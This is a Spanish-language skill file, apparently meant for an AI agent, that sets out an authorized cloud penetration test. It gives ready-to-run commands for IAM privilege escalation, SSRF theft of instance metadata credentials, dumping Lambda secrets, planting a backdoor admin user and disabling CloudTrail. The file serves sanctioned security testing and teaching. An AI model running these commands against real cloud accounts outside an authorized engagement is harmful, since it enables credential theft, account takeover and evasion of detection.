---`r`n---
name: conducting-cloud-penetration-testing
description: 'Esta habilidad describe metodologías para realizar pruebas de penetración autorizadas contra entornos en la nube AWS, Azure y GCP. Cubre el entendimiento del modelo de responsabilidad compartida para definir el alcance de las pruebas, aprovechar herramientas específicas de la nube como Pacu y ScoutSuite, explotar configuraciones maliciosas de IAM, probar SSRF hacia servicios de metadatos de la nube, y reportar hallazgos alineados con la matriz MITRE ATT&CK Cloud.

  '
domain: cybersecurity
subdomain: cloud-security
tags:
- cloud-pentesting
- offensive-security
- aws-exploitation
- shared-responsibility
- mitre-attack-cloud
nist_ai_rmf:
- MEASURE-2.7
- MAP-5.1
- MANAGE-2.4
atlas_techniques:
- AML.T0070
- AML.T0066
- AML.T0082
d3fend_techniques:
- Token Binding
- Restore Access
- Application Protocol Command Analysis
- Reissue Credential
- Network Isolation
nist_csf:
- PR.IR-01
- ID.AM-08
- GV.SC-06
- DE.CM-01
mitre_attack:
- T1078.004
- T1580
- T1530
- T1538
---`r`n# Realizar Pruebas de Penetración en la Nube

## Cuándo Usar

- Cuando se realicen evaluaciones de seguridad autorizadas de entornos en la nube antes del despliegue en producción
- Cuando se validen controles de seguridad en la nube tras un cambio arquitectónico mayor o migración
- Cuando los requisitos de cumplimiento exijan pruebas de penetración anuales de infraestructura en la nube
- Cuando se evalúe la preparación para incidentes simulando escenarios realistas de ataques basados en la nube
- Cuando se asesore sobre riesgos de movimiento lateral en entornos multi-cuenta o multi-nube

**No usar** para pruebas no autorizadas contra cuentas en la nube, para probar infraestructura propia del proveedor de servicios en la nube (cubierta por el modelo de responsabilidad compartida), ni para simular DDoS sin aprobación explícita del proveedor de la nube.

## Requisitos Previos

- Autorización escrita del propietario de la cuenta en la nube y documento que defina el alcance
- Aceptación de la política de pruebas de penetración para AWS, Azure o GCP (AWS ya no requiere aprobación previa para la mayoría de servicios)
- Cuenta de prueba aislada o cuenta de producción explícitamente limitada con procedimientos de "breakglass"
- Herramientas ofensivas específicas de la nube instaladas: Pacu (AWS), ScoutSuite, Prowler, CloudFox
- Matriz MITRE ATT&CK Cloud para clasificación de hallazgos

## Flujo de Trabajo

### Paso 1: Definir Alcance y Reglas del Encargo

Establecer límites de prueba basados en el modelo de responsabilidad compartida. El cliente es responsable de las configuraciones, políticas IAM, seguridad de aplicaciones y protección de datos. El proveedor de la nube gestiona la infraestructura física, hipervisor y componentes internos de servicios gestionados.

```
Cloud Penetration Test Scope Document
=======================================
Target: AWS Account 123456789012 (Production)
Testing Window: 2025-02-24 08:00 UTC to 2025-02-28 18:00 UTC
Authorization: Signed by CISO, dated 2025-02-20

IN SCOPE:
  - IAM users, roles, policies, and cross-account trust
  - EC2 instances, security groups, and network ACLs
  - S3 bucket policies and data access controls
  - Lambda functions, API Gateway endpoints
  - RDS/DynamoDB access controls and encryption
  - EKS cluster RBAC and network policies
  - CloudTrail, Config, and monitoring gaps

OUT OF SCOPE:
  - AWS managed service internals (RDS engine, Lambda runtime)
  - DDoS attacks or volumetric testing
  - Physical infrastructure or hypervisor attacks
  - Social engineering of AWS support

EMERGENCY CONTACT: security-ops@company.com, +1-555-0199
```

### Paso 2: Reconocimiento y Enumeración en la Nube

Usar herramientas específicas de la nube para enumerar el espacio de ataque: servicios expuestos, IPs públicas, buckets S3, configuraciones IAM y puntos finales de metadatos.

```bash
# ScoutSuite multi-cloud assessment
scout suite aws --profile target-account --report-dir ./scout-report

# Prowler comprehensive AWS security assessment
prowler aws -M json-ocsf -o ./prowler-output --profile target-account

# CloudFox for identifying privilege escalation paths
cloudfox aws --profile target-account all-checks

# Enumerate public S3 buckets
for bucket in $(aws s3api list-buckets --query 'Buckets[*].Name' --output text); do
  aws s3api get-bucket-policy-status --bucket $bucket 2>/dev/null | grep -q "true" && echo "PUBLIC: $bucket"
done

# Check for IMDS v1 (vulnerable to SSRF)
aws ec2 describe-instances \
  --query 'Reservations[*].Instances[*].[InstanceId,MetadataOptions.HttpTokens]' \
  --output table
```

### Paso 3: Prueba de Escalación de Privilegios en IAM

Usar Pacu para identificar y explotar malconfiguraciones de IAM que permitan elevar privilegios desde un punto de inicio con permisos limitados hasta acceso administrativo.

```bash
# Initialize Pacu session
pacu

# Set stolen or test credentials
set_keys --key-alias test-creds

# Run IAM enumeration modules
run iam__enum_users_roles_policies_groups
run iam__enum_permissions

# Check for privilege escalation paths
run iam__privesc_scan

# Common escalation paths to test:
# 1. iam:CreatePolicyVersion - Create new policy version with admin access
# 2. iam:AttachUserPolicy - Attach AdministratorAccess to self
# 3. iam:PassRole + lambda:CreateFunction - Create Lambda with admin role
# 4. iam:PassRole + ec2:RunInstances - Launch EC2 with admin instance profile
# 5. sts:AssumeRole - Cross-account role assumption without MFA condition
```

### Paso 4: Explotación de SSRF hacia Servicio de Metadatos de la Nube

Probar aplicaciones web en busca de vulnerabilidades de Server-Side Request Forgery que puedan acceder al servicio de metadatos de instancia (IMDS) en 169.254.169.254 para robar credenciales de IAM.

```bash
# Test for IMDS v1 access (no token required)
curl http://169.254.169.254/latest/meta-data/iam/security-credentials/

# Test for IMDS v2 (requires token - more secure)
TOKEN=$(curl -X PUT "http://169.254.169.254/latest/api/token" \
  -H "X-aws-ec2-metadata-token-ttl-seconds: 21600")
curl -H "X-aws-ec2-metadata-token: $TOKEN" \
  http://169.254.169.254/latest/meta-data/iam/security-credentials/

# Azure IMDS equivalent
curl -H "Metadata:true" \
  "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/"

# GCP metadata service
curl -H "Metadata-Flavor: Google" \
  "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token"
```

### Paso 5: Movimiento Lateral y Acceso a Datos

Probar asunciones de roles entre cuentas, conexiones VPC peer-to-peer y acceso a recursos compartidos para mapear oportunidades de movimiento lateral.

```bash
# Enumerate cross-account role trusts
aws iam list-roles --query 'Roles[?AssumeRolePolicyDocument.Statement[?Principal.AWS!=`null`]].[RoleName,Arn]' --output table

# Test cross-account assumption
aws sts assume-role \
  --role-arn arn:aws:iam::987654321098:role/CrossAccountRole \
  --role-session-name pentest-session

# Enumerate accessible S3 data with stolen credentials
aws s3 ls --recursive s3://target-bucket/ --summarize

# Check Lambda environment variables for secrets
aws lambda list-functions --query 'Functions[*].[FunctionName]' --output text | while read fn; do
  aws lambda get-function-configuration --function-name "$fn" \
    --query 'Environment.Variables' --output json 2>/dev/null
done
```

### Paso 6: Prueba de Persistencia y Evitación de Detección

Evaluar si la organización detecta mecanismos de persistencia como nuevos usuarios IAM, claves de acceso, backdoors en Lambda o deshabilitación de CloudTrail.

```bash
# Test: Create backdoor IAM user (authorized test only)
aws iam create-user --user-name pentest-backdoor
aws iam create-access-key --user-name pentest-backdoor
aws iam attach-user-policy --user-name pentest-backdoor \
  --policy-arn arn:aws:iam::aws:policy/AdministratorAccess

# Test: Disable CloudTrail (verify GuardDuty alerts)
aws cloudtrail stop-logging --name management-trail

# Test: Create Lambda for persistence (authorized test only)
# Verify: Did GuardDuty generate Stealth:IAMUser/CloudTrailLoggingDisabled?
# Verify: Did Security Hub alert on the new admin user?

# CLEANUP: Remove all persistence artifacts after testing
aws iam delete-access-key --user-name pentest-backdoor --access-key-id AKIAEXAMPLE
aws iam detach-user-policy --user-name pentest-backdoor \
  --policy-arn arn:aws:iam::aws:policy/AdministratorAccess
aws iam delete-user --user-name pentest-backdoor
aws cloudtrail start-logging --name management-trail
```

### Paso 7: Reportar Hallazgos con Mapeo MITRE ATT&CK

Documentar todos los hallazgos mapeados a la matriz MITRE ATT&CK Cloud con severidad, prueba de concepto, impacto empresarial y guía de mitigación.

## Conceptos Clave

| Término | Definición |
|---------|------------|
| Modelo de Responsabilidad Compartida | Marco de seguridad en la nube donde el proveedor se encarga de infraestructura física y el cliente de configuraciones, datos y controles de acceso |
| IMDS | Servicio de Metadatos de Instancia en 169.254.169.254 que proporciona identidad de instancia, credenciales y datos de configuración; IMDSv2 requiere autenticación con tokens |
| Escalación de Privilegios | Explotar malconfiguraciones IAM para elevar desde permisos limitados a acceso administrativo dentro de una cuenta en la nube |
| Movimiento Lateral | Usar credenciales comprometidas o relaciones de confianza para acceder a recursos en otras cuentas, VPCs u otros proveedores de servicios en la nube |
| Pacu | Marco de explotación enfocado en AWS con módulos para enumeración, escalado y persistencia |
| ScoutSuite | Herramienta de auditoría multi-nube (AWS, Azure, GCP) que recopila datos de configuración y genera informes HTML con hallazgos de riesgo |
| MITRE ATT&CK Cloud | Matriz específica de tácticas y técnicas adversariales para entornos en la nube incluyendo Inicio de Acceso, Ejecución, Persistencia y Extracción |

## Herramientas y Sistemas

- **Pacu**: Marco de explotación enfocado en AWS con módulos para enumeración IAM, escalado de privilegios y pruebas de persistencia
- **ScoutSuite**: Herramienta de auditoría multi-nube (AWS, Azure, GCP) que genera informes completos de riesgo a partir de la recopilación de datos API
- **CloudFox**: Herramienta de enumeración para AWS y Azure que identifica rutas de ataque, vectores de escalado de privilegios y oportunidades de acceso a datos
- **Prowler**: Herramienta abierta de evaluación de seguridad en la nube con más de 300 controles distribuidos entre AWS, Azure y GCP
- **Cartography**: Herramienta basada en Neo4j que mapea relaciones entre recursos en la nube para análisis visual de rutas de ataque

## Escenarios Comunes

### Escenario: SSRF en Aplicación Web conduce a Compromiso Completo de Cuenta

**Contexto**: Un tester de penetración descubre una vulnerabilidad SSRF en una aplicación web alojada en una instancia EC2 que ejecuta IMDSv1. La instancia tiene un rol IAM con permisos amplios sobre S3 y Lambda.

**Enfoque**:
1. Explotar el SSRF para acceder a http://169.254.169.254/latest/meta-data/iam/security-credentials/<role-name>
2. Extraer credenciales temporales de IAM (AccessKeyId, SecretAccessKey, SessionToken)
3. Usar las credenciales para enumerar buckets S3 accesibles y descargar datos sensibles
4. Verificar si el rol tiene iam:PassRole + lambda:CreateFunction para escalado de privilegios a administrador
5. Documentar la cadena completa de ataque desde SSRF hasta compromiso del nivel de cuenta
6. Recomendar: exigir IMDSv2, reducir alcance del rol IAM, agregar políticas de punto final VPC bloqueando acceso al IMDS desde capa de aplicación

**Errores comunes**: No probar la enfoque separado entre IMDSv1 e IMDSv2 da resultados incompletos. Olvidar limpiar artefactos de prueba (usuarios backdoor, funciones Lambda) deja vulnerabilidades reales tras la evaluación.

## Formato de Salida

```
Cloud Penetration Test Report
===============================
Target: AWS Account 123456789012 (Production)
Testing Period: 2025-02-24 to 2025-02-28
Methodology: MITRE ATT&CK Cloud + OWASP Cloud Testing Guide
Tester: Security Team - Authorized Engagement

EXECUTIVE SUMMARY:
  Starting with read-only developer credentials, the assessment achieved
  full administrative access to the production account within 3 hours through
  an IAM privilege escalation chain. 47 findings identified across 7 ATT&CK tactics.

CRITICAL FINDINGS:
[PT-001] IAM Privilege Escalation via iam:CreatePolicyVersion
  ATT&CK: T1098.001 (Account Manipulation: Additional Cloud Credentials)
  Severity: CRITICAL
  Starting Point: Developer role with iam:CreatePolicyVersion permission
  Impact: Full administrative access to all account resources
  Evidence: Created policy version granting iam:* and s3:* to test role
  Remediation: Remove iam:CreatePolicyVersion from developer roles, add permission boundary

[PT-002] SSRF to IMDS Credential Theft
  ATT&CK: T1552.005 (Unsecured Credentials: Cloud Instance Metadata API)
  Severity: CRITICAL
  Starting Point: Web application URL parameter vulnerable to SSRF
  Impact: Extracted IAM role credentials with S3 and Lambda access
  Remediation: Enforce IMDSv2, apply WAF rules for SSRF, restrict IAM role scope

FINDING SUMMARY BY MITRE ATT&CK TACTIC:
  Initial Access:       4 findings
  Execution:            3 findings
  Persistence:          6 findings
  Privilege Escalation: 8 findings (3 Critical)
  Defense Evasion:      5 findings
  Credential Access:    7 findings
  Discovery:           14 findings
  Total:               47 findings
```